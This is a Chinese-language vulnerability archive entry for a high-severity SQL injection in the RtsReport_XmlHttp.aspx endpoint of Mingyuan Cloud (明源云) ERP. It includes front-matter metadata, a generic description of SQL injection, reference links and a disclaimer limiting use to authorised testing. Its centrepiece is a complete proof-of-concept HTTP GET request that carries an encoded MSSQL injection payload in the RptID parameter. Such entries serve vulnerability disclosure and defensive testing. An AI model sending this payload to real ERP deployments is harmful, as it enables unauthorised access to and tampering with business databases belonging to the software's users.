---
title: 明源云-ERP RtsReport_XmlHttp.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 明源云
product: 明源云ERP
published: '2025-08-06 11:12:05'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/bf5876c1-6868-428d-9ea4-eee647c88a81
biupoc_url: https://poc.biu.life/ti/LDTX4DvQP4pgdlR8qKDQ9SCo9uAwB-pd_XKW9-ICz2rVzjD9Ua_qsF7fXKCmkgdi08ccbLoTONRAURkYBgY5GsK31T7Nk1sIVr1I3TIqxA
references:
- https://www.ddpoc.com/DVB-2025-9821.html
- http://wiki.tidesec.com/log
- https://www.gm7.org/archives/41059
- https://security.zone.ci/secarticles/wx/496418.html
- https://www.gm7.org/archives/32778
- https://ddpoc.com/DVB-2025-9821.html
- https://www.cnblogs.com/0day-li/p/19007085
---

# 明源云-ERP RtsReport_XmlHttp.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LDTX4DvQP4pgdlR8qKDQ9SCo9uAwB-pd_XKW9-ICz2rVzjD9Ua_qsF7fXKCmkgdi08ccbLoTONRAURkYBgY5GsK31T7Nk1sIVr1I3TIqxA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：明源云ERP
- **收录日期**：2025-08-06 11:12:05
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /Report/RtsReport_XmlHttp.aspx/?ywtype=SaveGeneralParam&RptID=1%27%2B(SELECT%20CHAR(65)%2BCHAR(119)%2BCHAR(102)%2BCHAR(103)%20WHERE%204294%3D4294%20AND%203472%20IN%20(SELECT%20(CHAR(113)%2BCHAR(107)%2BCHAR(106)%2BCHAR(113)%2BCHAR(113)%2B(SELECT%20(CASE%20WHEN%20(3472%3D3472)%20THEN%20CHAR(49)%20ELSE%20CHAR(48)%20END))%2BCHAR(113)%2BCHAR(107)%2BCHAR(98)%2BCHAR(118)%2BCHAR(113))))%2B%27 HTTP/1.1
```

独立文件：[`pocs/2025/2025_明源云-erp-rtsreport-xmlhttp-aspx-sql注入漏洞.http`](../../pocs/2025/2025_明源云-erp-rtsreport-xmlhttp-aspx-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/bf5876c1-6868-428d-9ea4-eee647c88a81
- https://www.ddpoc.com/DVB-2025-9821.html
- http://wiki.tidesec.com/log
- https://www.gm7.org/archives/41059
- https://security.zone.ci/secarticles/wx/496418.html
- https://www.gm7.org/archives/32778
- https://ddpoc.com/DVB-2025-9821.html
- https://www.cnblogs.com/0day-li/p/19007085
